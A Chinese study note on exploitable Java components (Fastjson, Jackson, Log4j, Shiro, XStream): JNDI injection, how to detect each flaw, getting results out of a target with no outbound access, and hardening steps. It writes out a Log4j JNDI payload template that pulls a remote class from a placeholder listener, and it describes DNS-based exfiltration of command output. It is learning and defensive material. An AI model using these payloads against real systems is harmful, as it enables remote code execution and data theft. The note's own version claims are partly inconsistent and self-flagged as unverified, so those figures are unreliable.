---
tags: [安全, Web, 待核对]
---

# Java 组件漏洞与不出网利用

Java 的 [JSON](https://developer.mozilla.org/zh-CN/docs/Web/JavaScript/Reference/Global_Objects/JSON) 解析、日志、认证、[XML](https://developer.mozilla.org/zh-CN/docs/Web/XML/XML_introduction) 转换都靠第三方组件，这些组件解析外部数据时会把执行流引到 [JNDI](https://docs.oracle.com/javase/tutorial/jndi/) 的 RMI/LDAP 服务或本地 gadget；目标不回显、不出网时，还要换信道把结果带出来。

## 成立条件是库被引用、变量可控、版本在影响范围

三条缺一不可：依赖里确实引入了有问题的库；外部输入能流到该库的解析函数；版本落在公开影响范围。依赖从依赖树核，见 [[SCA 组件依赖分析]]；版本与 CVE 查阿里云漏洞库：编号、影响版本、POC、武器库。

## 五个组件各有一个能被外部输入踩到的解析点

- **Fastjson**：1.2.24 默认开 `autoType`，`{"@type":"..."}` 指定类；1.2.25 起加黑名单，1.2.41、1.2.47、1.2.68 均被绕过，1.2.68 起有 `safeMode`。见 [[FastJson 反序列化与 JNDI 注入]]。
- **Jackson**：开 `enableDefaultTyping()` 后 `@class` 可控，典型是 CVE-2017-7525；多态默认不开，先确认配置。
- **Log4j**：`logger.info()`、`logger.error()` 记下的字符串里写 `${jndi:ldap://<监听地址>/<类名>}`，lookup 时拉远程类；CVE-2021-44228 覆盖 2.0-beta9~2.14.1，2.15.0 修不全，2.17.0 收口。见 [[Log4j2 日志注入]]。
- **Shiro**：勾「记住我」才生成 `rememberMe` Cookie，内容是硬编码密钥加密的序列化数据，解密后走 CommonsCollections 一类链，CVE-2016-4437。见 [[Shiro 反序列化利用链]]。
- **XStream**：XML 里直接写类名，1.4.16 之前漏洞成串；安全用法是显式 `allowTypes` 白名单。

## JNDI 是这些 payload 共用的落地通道

`InitialContext.lookup()` 拿到地址就去命名服务取对象；绑 `Reference` 后目标按 factory 加载 class，和 PHP 远程文件包含同理。JNDI 不是漏洞，是渠道，见 [[JNDI 注入]]。

教材给的线是 RMI 到 8u113、LDAP 到 8u191；机制是 8u121 起 `com.sun.jndi.rmi.object.trustURLCodebase` 默认 false，8u191 起 LDAP 同名项也关。越线后远程 codebase 不加载，只能打本地 gadget；版本看应用自带的 JDK。

## 黑盒先看特征强弱，白盒直接全局搜

- **Shiro 强特征**：Cookie 里有 `rememberMe` 基本就定了。
- **Fastjson、Jackson 弱**：请求体是 JSON 或报错带 `fastjson`、`jackson` 字样，只算可能。
- **XStream 也弱**：有 XML 收发就往上试。
- **Log4j 几乎无特征**：不知哪行打了日志，所有输入点都插 `${jndi:...}`。

白盒用 `Ctrl+Shift+F` 搜 `JSON.parseObject`、`log.info`、`log.error`、`fromXML`、`rememberMe`、`InitialContext`，再顺变量看能否到调用点。教材认为黑盒只提供测试方式。

## 不出网时三条信道：带外、写文件、回显

1. **带外**：让目标解析 DNSLog 域名，最通用，DNS 是解析基础、防火墙不敢全关；坑是记录被污染、有延迟，有的位置只认 LDAP，见 [[不回显带外通信]]。
2. **写静态文件**：把结果重定向进 Web 可访问目录的 `.txt`、`.js`、`.html` 再访问，要求目录可写、可访问。
3. **回显到响应**：结果拼进当前请求响应，或落[[内存马]]（Filter、Servlet 等）另请求读，见 [[内存马]]；报错也能带出一部分。

前两条要能出网或有写权限；否则只剩延迟、布尔差异。JNDI 反连本身要出网，否则只能打本地 gadget。

## 一条仿商城源码的审计顺序

搜 Fastjson 命中 4 处，`admin/product` 的属性 JSON 交给 `ResponEntity` 解析（1.2.58），抓后台包换成 DNSLog 地址即回连；搜 `log.error`、`log.info` 得头像上传，文件名 `originalFileName` 进日志（2.0.10）。项目自带 JDK 1.8.0_36 打不通，换 1.8.0_112 才通；教材归因为「高于截止线」，但 1.8.0_36 低于 8u113，待核对。

## 加固落在升级与关闭远程加载

Log4j 升到 2.17.0 以上；Fastjson 开 `safeMode` 或升到 1.2.83 以上；Jackson 关 default typing、上白名单；XStream 显式 `allowTypes`；Shiro 换随机密钥、升到 1.4.2 以上。JNDI 侧启动参数关远程 codebase：`com.sun.jndi.ldap.object.trustURLCodebase=false`、`com.sun.jndi.rmi.object.trustURLCodebase=false`。

来源：第 67 天讲义；第 70 天视频笔记。

## 关联

- **前置** [[JNDI 注入]]：组件链最后都落到 `lookup()`，先用该篇 8u113/8u191 的版本表，判断 `trustURLCodebase` 关掉后还能否远程拉类。
- **前置** [[SCA 组件依赖分析]]：成立条件第一条靠它核：`mvn dependency:tree` 或 OpenSCA 查传递依赖里 fastjson、log4j-core 版本落在哪个区间。
- **特例** [[FastJson 反序列化与 JNDI 注入]]：Fastjson 一行结论的展开：`@type` 落地全看 `autoType` 与黑名单版本，1.2.24 无校验、1.2.68 起 `safeMode`。
- **特例** [[Log4j2 日志注入]]：Log4j 一行展开：`logger.error` 里的 `${jndi:ldap:…}` 由 Lookup 求值，2.15.0 修不全、2.17.1 才收口。
- **后续** [[不回显带外通信]]：本篇不出网三条信道里的带外一条：组件链打通但不回显时，把命令输出编进 DNSLog 域名前缀，Windows 下反斜杠非法要先替换。

[[安全|返回安全]]

![[安全概念索引#组件与版本管理|专题导航]]
